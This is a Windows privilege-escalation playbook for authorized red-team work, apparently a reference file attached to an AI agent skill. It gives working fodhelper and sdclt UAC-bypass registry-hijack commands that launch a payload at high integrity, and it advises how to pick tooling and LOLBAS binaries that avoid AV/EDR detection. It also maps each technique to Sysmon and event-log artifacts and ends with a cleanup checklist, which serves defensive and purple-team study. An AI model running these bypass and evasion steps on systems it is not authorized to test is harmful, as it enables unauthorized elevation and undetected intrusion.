# Windows Privesc Bypass Playbook — `godmode-windows-privesc`

UAC bypasses, AV/EDR-awareness (concept level), and the log/telemetry + cleanup each path leaves. Authorized testing only. Each technique is tied to the defense it defeats and the observable it generates — the point is to **exercise and document** detection, not to ship novel evasion. `SKILL.md` carries the concept summary; this is the long tail.

---

## 1. UAC bypass — admin Medium → High integrity

UAC bypass only lifts an **admin's own filtered token** from medium to high integrity. It is *not* cross-user privesc: a standard (non-admin) user still needs a real escalation. Use it after you already have a medium-integrity admin context and need high integrity to touch `HKLM`, install services, dump LSASS, etc.

The reliable family hijacks a **user-writable registry key** that an `autoElevate=true`, Microsoft-signed binary reads on launch — fileless, revert by deleting the key.

```cmd
:: fodhelper.exe — ms-settings protocol handler, no file drop (Win10/11)
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /ve /d "cmd.exe /c C:\tmp\p.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /t REG_SZ /d "" /f
fodhelper.exe
reg delete "HKCU\Software\Classes\ms-settings" /f                  :: CLEANUP

:: computerdefaults.exe — same ms-settings hijack, alternate trigger
computerdefaults.exe

:: sdclt.exe — HKCU\Software\Classes\Folder\shell\open\command (older builds) or App Paths variant
reg add "HKCU\Software\Classes\Folder\shell\open\command" /ve /d "C:\tmp\p.exe" /f
reg add "HKCU\Software\Classes\Folder\shell\open\command" /v DelegateExecute /t REG_SZ /d "" /f
sdclt.exe
reg delete "HKCU\Software\Classes\Folder" /f                       :: CLEANUP

:: ICMLuaUtil / CMLuaUtil COM elevation-moniker interfaces; CMSTP .inf auto-elevation — see UACME
```

**UACME (hfiref0x)** indexes 70+ numbered techniques mapped to specific builds (method 33 = fodhelper, method 70 = IFEO/silent-process-exit style, etc.). Pick by the target build; the registry-hijack family is the most reliable and fileless. Microsoft treats "default UAC settings" bypasses as *not a security boundary*, so many are unpatched by design — but each is well-signatured by EDR.

**Defeats / observable:** defeats the consent prompt only. Leaves Sysmon EID 12/13 on the hijacked `HKCU\Software\Classes\...` key and EID 1 showing a Microsoft-signed auto-elevating binary (`fodhelper.exe`/`sdclt.exe`/`computerdefaults.exe`/`cmstp.exe`) spawning a child with a **medium→high integrity jump** and an unusual child process. The integrity inversion and the transient `HKCU\Software\Classes` command key are the tells — not the binary (which is legitimately signed).

---

## 2. AV/EDR awareness (concept, within RoE)

Privesc tooling is heavily signatured. The goal here is to understand *why* a path is noisy and choose the quieter equivalent — not to package novel evasion.

- **Prefer manual enumeration.** `accesschk`, `sc qc`, `reg query`, `Get-CimInstance Win32_Service` (or legacy `wmic service` on builds before Win11 24H2), `schtasks /query`, `icacls` are built-in and quiet. They reveal the same misconfigs winPEAS does without dropping a flagged script.
- **Compiled over scripted.** PowerUp (PowerShell) trips **AMSI** and **ETW** AMSI/PowerShell logging almost immediately. **SharpUp** (compiled C#) is AMSI-friendlier for the same checks. Where PowerShell is unavoidable, in-memory execution (`IEX (download)`) at least avoids a file on disk — but ScriptBlock logging (EID 4104) still captures it.
- **LOLBAS substitution.** Using signed Living-Off-The-Land binaries (`rundll32`, `msiexec`, `schtasks`, `fodhelper`, `installutil`, `regsvr32`) for a step means the binary itself won't alert — the **parent/child lineage and integrity anomaly** become the detection surface instead. See the LOLBAS project for the current catalog of binaries and their abusable args.
- **Potato binaries have known hashes.** GodPotato/PrintSpoofer/JuicyPotatoNG are detected on-write by most AV. Expect a hit; plan the detection test into the engagement. If stealth is a scoped objective, that is a tooling/C2 problem (reflective loading, obfuscation) handled under `godmode-redteam-ops`, not something to bake into a drop-in LPE tool here.
- **ASR rules** ("Block credential stealing from lsass", "Block process creations from PSExec and WMI", "Block executable content from email/Office") catch a lot of MSI/LOLBin/credential abuse regardless of the specific tool.

**Rule of thumb:** on a monitored host, assume you are detected and treat the engagement question as *"did the blue team catch it, and how fast?"* — that answer is the finding.

---

## 3. Log & telemetry each path generates (purple-team map)

| Path | Primary artifacts (hunt for these) |
|---|---|
| Potato (SeImpersonate) | Sysmon EID 1 (service account / `spoolsv.exe` parent → SYSTEM `cmd`), EID 17/18 named-pipe impersonation; Security 4672/4673/4674 |
| UAC bypass | Sysmon EID 12/13 on `HKCU\Software\Classes\...\command`; EID 1 auto-elevating binary → medium→high child |
| Service binPath/ImagePath abuse | Security 4697, System 7045; Sysmon EID 13 on `Services\<svc>` `ImagePath`; `services.exe` child |
| Unquoted path | EID 1 execution of a binary from a non-standard dir (`C:\Program.exe`), service-start context |
| DLL hijack | Sysmon EID 7 (image load) of an unsigned/unexpected DLL from a writable path |
| AlwaysInstallElevated | EID 1 `msiexec /i` of an MSI from a temp/profile path as SYSTEM; EID 11 MSI write |
| SeBackup hive dump | EID 1 `reg save`/`esentutl`/`diskshadow`/`robocopy /b`; access to `\HarddiskVolumeShadowCopy` |
| Kernel/driver LPE (CLFS/AFD/BYOVD) | EID 6 new driver load; crash/bugcheck telemetry; SYSTEM shell with unprivileged parent |

---

## 4. Cleanup checklist (run before close; record each action)

```cmd
:: services
sc config <svc> binpath= "<ORIGINAL BINPATH>"
reg add HKLM\SYSTEM\CurrentControlSet\Services\<svc> /v ImagePath /t REG_EXPAND_SZ /d "<ORIGINAL>" /f
sc delete <added-svc>
:: UAC-bypass keys
reg delete "HKCU\Software\Classes\ms-settings" /f
reg delete "HKCU\Software\Classes\Folder" /f
:: dropped payloads / artifacts
del C:\tmp\p.exe C:\tmp\evil.msi "C:\Program.exe" C:\path\missing.dll 2>nul
:: hive / NTDS dumps + VSS exposures
del C:\tmp\sam.save C:\tmp\system.save C:\tmp\security.save C:\tmp\ntds.dit 2>nul
diskshadow /s delete-shadow-script.txt     :: remove any shadow copy you created
:: accounts / group membership
net localgroup administrators <user> /delete
net user <added-user> /delete
:: restore any replaced/own-taken binary from your backup and re-apply original ACLs/owner
:: verify
autorunsc.exe -accepteula -a * -c      :: diff against baseline — confirm no residue
```

Leaving a modified `binPath`, an orphaned service, a UAC-hijack key, or a SUID-equivalent artifact behind is both a detection giveaway and a production-stability risk. **Document host + mechanism + exact change + timestamp + restore command** in the engagement log, and verify the restore.
